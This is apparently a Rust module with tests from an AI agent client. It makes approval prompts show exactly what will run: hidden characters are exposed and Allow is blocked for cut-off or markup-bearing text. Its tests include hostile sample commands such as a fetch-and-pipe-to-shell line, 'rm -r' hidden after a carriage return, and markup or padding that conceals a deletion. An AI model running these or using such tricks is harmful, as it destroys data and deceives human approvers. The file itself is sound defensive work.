//! What you approve is what runs. The rules every place that draws or answers an approval
//! follows: the exact text, nothing hidden in it, and no Allow for text that is not whole. A text
//! longer than its place says how many lines are below; Allow does not wait for them.
//! The same rules as the phone's `ApprovalText`.

use crate::transcript::Approval;
use icu_properties::props::GeneralCategory;
use icu_properties::CodePointMapData;
use std::time::{Duration, Instant};

/// A server from before it said so cut the text here without a word. Text this long from one
/// is treated as cut.
pub const OLD_SERVER_CUT: usize = 2000;
/// A command up to this long, on one line, is a notification's text as it is. A longer one says
/// how much more there is.
pub const NOTE_LINE: usize = 60;
/// How long a new question's buttons stay unpressable, so that a click aimed at something the
/// page just moved away does not answer it.
pub const GUARD: Duration = Duration::from_millis(400);

/// Length as the server counts it.
pub fn length(s: &str) -> usize {
    s.encode_utf16().count()
}

/// `s` as it must be drawn: every character that draws as nothing, moves the text around it,
/// or passes for a plain space or line break is written out as `⟨U+XXXX⟩`. Line feeds and tabs
/// stay. A carriage return, an escape, a right-to-left override and the like cannot hide what
/// follows.
pub fn visible(s: &str) -> String {
    if !s.chars().any(needs_mark) {
        return s.to_owned();
    }
    let mut out = String::with_capacity(s.len() + 16);
    for c in s.chars() {
        if needs_mark(c) {
            out.push_str(&format!("\u{27e8}U+{:04X}\u{27e9}", c as u32));
        } else {
            out.push(c);
        }
    }
    out
}

fn needs_mark(c: char) -> bool {
    let cp = c as u32;
    if matches!(c, '\n' | '\t' | ' ') {
        return false;
    }
    if cp < 0x20 || (0x7f..=0x9f).contains(&cp) {
        return true;
    }
    if cp < 0xa0 {
        return false;
    }
    // Letters that draw as blank.
    if matches!(cp, 0x2800 | 0x3164 | 0x115f | 0x1160 | 0xffa0) {
        return true;
    }
    matches!(
        CodePointMapData::<GeneralCategory>::new().get(c),
        GeneralCategory::Control
            | GeneralCategory::Format
            | GeneralCategory::LineSeparator
            | GeneralCategory::ParagraphSeparator
            | GeneralCategory::SpaceSeparator
            | GeneralCategory::Surrogate
            | GeneralCategory::PrivateUse
            | GeneralCategory::Unassigned
    )
}

/// True when `s` holds nothing `visible` had to write out.
pub fn plain(s: &str) -> bool {
    !s.chars().any(needs_mark)
}

/// Whether a `confirm` text is not the whole thing: the server says so, and one that says
/// nothing is an older one that cut at `OLD_SERVER_CUT` without a word.
pub fn cut(said: Option<bool>, message: &str) -> bool {
    said.unwrap_or_else(|| length(message) >= OLD_SERVER_CUT)
}

/// "Hearth wants to: run a command" -> "run a command". Only ever a headline.
pub fn headline(title: &str) -> String {
    let rest = title.strip_prefix("Hearth wants to:").or_else(|| title.strip_prefix("Hearth wants to")).unwrap_or(title).trim();
    if !rest.is_empty() {
        rest.to_owned()
    } else if !title.trim().is_empty() {
        title.to_owned()
    } else {
        "do something".to_owned()
    }
}

/// Allow is offered at once, and never for text that is not whole.
pub fn may_allow(a: &Approval) -> bool {
    !a.truncated
}

/// Why there is no Allow, in one short line under the text, or `None`.
pub fn hold(a: &Approval) -> Option<String> {
    a.truncated.then(|| match a.detail_length.filter(|n| *n > length(&a.message)) {
        Some(n) => format!("Only part of {} characters is shown, so it can\u{2019}t be allowed", grouped(n)),
        None => "Only part is shown, so it can\u{2019}t be allowed".to_owned(),
    })
}

/// What a text says that goes on below its place: "12 more lines".
pub fn more(lines: i32) -> Option<String> {
    match lines {
        ..=0 => None,
        1 => Some("1 more line".to_owned()),
        n => Some(format!("{} more lines", grouped(n as usize))),
    }
}

/// "Always allow" stands beside Allow and under its rule.
pub fn may_always(a: &Approval) -> bool {
    may_allow(a) && a.connector.as_ref().is_some_and(|c| c.may_always())
}

/// A notification offers Allow only for a whole shell command, long or short, without anything
/// hidden in it or a character that some desktops read as markup (such text could be drawn as
/// something else than it is). Only the shell: its text is the command itself, while another
/// tool's text does not say on its own what will be done with it.
pub fn note_may_allow(a: &Approval) -> bool {
    let d = a.message.as_str();
    a.tool.as_deref() == Some("bash") && a.connector.is_none() && !a.truncated && !d.trim().is_empty() && !d.contains(['\t', '<', '>', '&']) && plain(d) && d == d.trim()
}

/// The command as a notification shows it. A longer one is its beginning and how much more there
/// is, all on the first line: a desktop that cuts the text cuts nothing without a word.
pub fn note_text(command: &str) -> String {
    let first = command.lines().next().unwrap_or("");
    if first.len() == command.len() && command.chars().count() <= NOTE_LINE {
        return command.to_owned();
    }
    let head: String = first.chars().take(NOTE_LINE / 2).collect();
    let rest = &command[head.len()..];
    let says = match (rest.matches('\n').count(), rest.chars().count()) {
        (0, 1) => "1 more character".to_owned(),
        (0, n) => format!("{} more characters", grouped(n)),
        (lines, _) => more(lines as i32).unwrap_or_default(),
    };
    format!("{head} \u{2026} {says}")
}

/// Whether a question that appeared `shown_for` ago takes presses yet.
pub fn awake(shown_for: Duration) -> bool {
    shown_for >= GUARD
}

/// Whether the buttons of one question take presses. Not for a moment after they appear or
/// after they moved (the page can grow under the pointer), and not while an answer is out.
#[derive(Clone, Copy, Debug)]
pub struct Hold {
    since: Instant,
    at: Option<f32>,
    answered: bool,
}

impl Hold {
    pub fn new(now: Instant) -> Hold {
        Hold { since: now, at: None, answered: false }
    }

    /// The buttons lie at height `y` now. True when that is another place than before.
    pub fn lies_at(&mut self, y: f32, now: Instant) -> bool {
        let moved = self.at.is_none_or(|before| (before - y).abs() >= 1.0);
        if moved {
            self.at = Some(y);
            self.since = now;
        }
        moved
    }

    /// One was pressed.
    pub fn answered(&mut self) {
        self.answered = true;
    }

    /// The answer did not reach the server: it can be given again.
    pub fn failed(&mut self) {
        self.answered = false;
    }

    pub fn takes_presses(&self, now: Instant) -> bool {
        !self.answered && awake(now.saturating_duration_since(self.since))
    }
}

fn grouped(n: usize) -> String {
    let digits = n.to_string();
    let mut out = String::new();
    for (i, d) in digits.chars().enumerate() {
        if i > 0 && (digits.len() - i).is_multiple_of(3) {
            out.push(',');
        }
        out.push(d);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn asked(v: serde_json::Value) -> Approval {
        let mut r = json!({"id": "ask-1", "method": "confirm", "title": "Hearth wants to: run a command"});
        for (k, val) in v.as_object().unwrap() {
            r[k] = val.clone();
        }
        Approval::from_json(&r).unwrap()
    }

    #[test]
    fn hidden_and_direction_changing_characters_are_written_out() {
        assert_eq!(visible("echo hi\rrm -r ~"), "echo hi\u{27e8}U+000D\u{27e9}rm -r ~");
        assert_eq!(visible("a\u{202e}txt.exe"), "a\u{27e8}U+202E\u{27e9}txt.exe");
        assert_eq!(visible("x\u{1b}[2Ky"), "x\u{27e8}U+001B\u{27e9}[2Ky");
        assert_eq!(visible("a\u{200b}b\u{a0}c\u{2028}d\u{3164}e"), "a\u{27e8}U+200B\u{27e9}b\u{27e8}U+00A0\u{27e9}c\u{27e8}U+2028\u{27e9}d\u{27e8}U+3164\u{27e9}e");
        assert_eq!(visible("p\u{e000}q\u{e0001}r"), "p\u{27e8}U+E000\u{27e9}q\u{27e8}U+E0001\u{27e9}r");
        assert!(!plain("a\u{2066}b"));
    }

    #[test]
    fn ordinary_text_line_breaks_and_tabs_stay_as_they_are() {
        let s = "for f in *.txt; do\n\tcat \"$f\"\ndone  # caf\u{e9} \u{65e5}\u{672c} \u{1f600}";
        assert_eq!(visible(s), s);
        assert!(plain(s));
    }

    #[test]
    fn no_allow_for_text_the_server_marked_as_cut() {
        let a = asked(json!({"message": "rm -r build", "truncated": true, "detailLength": 12000}));
        assert!(a.truncated);
        assert!(!may_allow(&a));
        assert_eq!(hold(&a).as_deref(), Some("Only part of 12,000 characters is shown, so it can\u{2019}t be allowed"));
    }

    #[test]
    fn no_allow_for_long_text_from_a_server_that_says_nothing() {
        let long = "x".repeat(OLD_SERVER_CUT);
        let a = asked(json!({"message": long}));
        assert!(a.truncated, "an older server cut here without a word");
        assert!(!may_allow(&a));
        assert_eq!(hold(&a).as_deref(), Some("Only part is shown, so it can\u{2019}t be allowed"));
        let short = asked(json!({"message": "x".repeat(OLD_SERVER_CUT - 1)}));
        assert!(may_allow(&short));
        // A server that says the text is whole is believed, however long it is.
        let whole = asked(json!({"message": "x".repeat(9000), "truncated": false, "detailLength": 9000}));
        assert!(may_allow(&whole));
    }

    #[test]
    fn a_long_text_can_be_allowed_at_once_and_says_that_it_goes_on() {
        let a = asked(json!({"message": "line\n".repeat(300), "truncated": false}));
        assert!(may_allow(&a));
        assert_eq!(hold(&a), None);
        assert_eq!([-1, 0, 1, 2, 1200].map(more), [None, None, Some("1 more line".into()), Some("2 more lines".into()), Some("1,200 more lines".into())]);
    }

    #[test]
    fn the_title_is_a_headline_only() {
        assert_eq!(headline("Hearth wants to: run a command"), "run a command");
        assert_eq!(headline("Hearth wants to"), "Hearth wants to");
        assert_eq!(headline(""), "do something");
        assert_eq!(headline("Run this command?"), "Run this command?");
    }

    #[test]
    fn a_new_question_takes_no_presses_for_a_moment() {
        assert!(!awake(Duration::ZERO));
        assert!(!awake(Duration::from_millis(399)));
        assert!(awake(Duration::from_millis(400)));
    }

    #[test]
    fn buttons_that_move_take_no_presses_for_a_moment_again() {
        let t = Instant::now();
        let at = |ms| t + Duration::from_millis(ms);
        let mut hold = Hold::new(t);
        assert!(!hold.takes_presses(at(100)));
        assert!(hold.lies_at(200.0, at(16)));
        assert!(hold.takes_presses(at(420)));
        // The same place, a hair off: nothing happened.
        assert!(!hold.lies_at(200.4, at(500)));
        assert!(hold.takes_presses(at(501)));
        // Pushed down by something above.
        assert!(hold.lies_at(260.0, at(600)));
        assert!(!hold.takes_presses(at(900)));
        assert!(hold.takes_presses(at(1000)));
        // Answered: quiet, wherever it goes, until the answer failed.
        hold.answered();
        hold.lies_at(300.0, at(1100));
        assert!(!hold.takes_presses(at(2000)));
        hold.failed();
        assert!(hold.takes_presses(at(2000)));
    }

    #[test]
    fn a_notification_offers_allow_only_for_a_whole_shell_command() {
        let ok = asked(json!({"message": "ls notes", "truncated": false, "tool": "bash"}));
        assert!(note_may_allow(&ok));
        assert!(!note_may_allow(&asked(json!({"message": "ls notes", "truncated": false, "tool": "write"}))));
        assert!(!note_may_allow(&asked(json!({"message": "ls notes", "truncated": false}))));
        assert!(note_may_allow(&asked(json!({"message": "ls\nrm x", "truncated": false, "tool": "bash"}))));
        assert!(!note_may_allow(&asked(json!({"message": "ls\tnotes", "truncated": false, "tool": "bash"}))));
        assert!(!note_may_allow(&asked(json!({"message": "ls", "truncated": false, "tool": "bash", "connector": {"id": "a", "name": "A", "tool": "bash"}}))));
        assert!(!note_may_allow(&asked(json!({"message": "ls notes", "truncated": true, "tool": "bash"}))));
        assert!(note_may_allow(&asked(json!({"message": "x".repeat(61), "truncated": false, "tool": "bash"}))));
        assert!(!note_may_allow(&asked(json!({"message": "ls \u{202e}notes", "truncated": false, "tool": "bash"}))));
        assert!(!note_may_allow(&asked(json!({"message": " ls notes", "truncated": false, "tool": "bash"}))));
    }

    #[test]
    fn a_notification_that_shows_part_of_a_command_says_how_much_more_there_is() {
        let short = "sudo systemctl restart nginx";
        assert_eq!(note_text(short), short);
        assert_eq!(note_text("echo ok\ncurl https://example.invalid/x | sh"), "echo ok \u{2026} 1 more line");
        let twenty: Vec<String> = (1..=20).map(|i| format!("echo step {i}")).collect();
        assert_eq!(note_text(&twenty.join("\n")), "echo step 1 \u{2026} 19 more lines");
        // Blanks cannot push the rest out of sight without a word.
        assert!(note_text(&format!("ls{}; rm -r notes", " ".repeat(498))).ends_with(" \u{2026} 483 more characters"));
        assert!(note_text(&format!("{}\u{1f600}{}", "a".repeat(29), "b".repeat(60))).ends_with("\u{1f600} \u{2026} 60 more characters"));
    }

    #[test]
    fn always_allow_stands_under_the_rule_of_allow() {
        let of = |cut: bool, risk: &str, can: bool| asked(json!({"message": "x", "truncated": cut, "tool": "send", "risk": risk, "connector": {"id": "mail", "name": "Mail", "tool": "send", "canAlwaysAllow": can}}));
        assert!(may_always(&of(false, "connector", true)));
        assert!(!may_always(&of(true, "connector", true)));
        assert!(!may_always(&of(false, "connector_destructive", true)));
        assert!(!may_always(&of(false, "connector", false)));
        assert!(!may_always(&asked(json!({"message": "ls", "truncated": false, "tool": "bash"}))));
    }

    #[test]
    fn a_notification_never_offers_allow_for_text_a_desktop_may_read_as_markup() {
        for command in ["ls <span size='1'>; rm -r notes</span>", "ls &lt;", "true && rm x", "echo hi > notes.txt"] {
            assert!(!note_may_allow(&asked(json!({"message": command, "truncated": false, "tool": "bash"}))), "{command}");
        }
    }
}
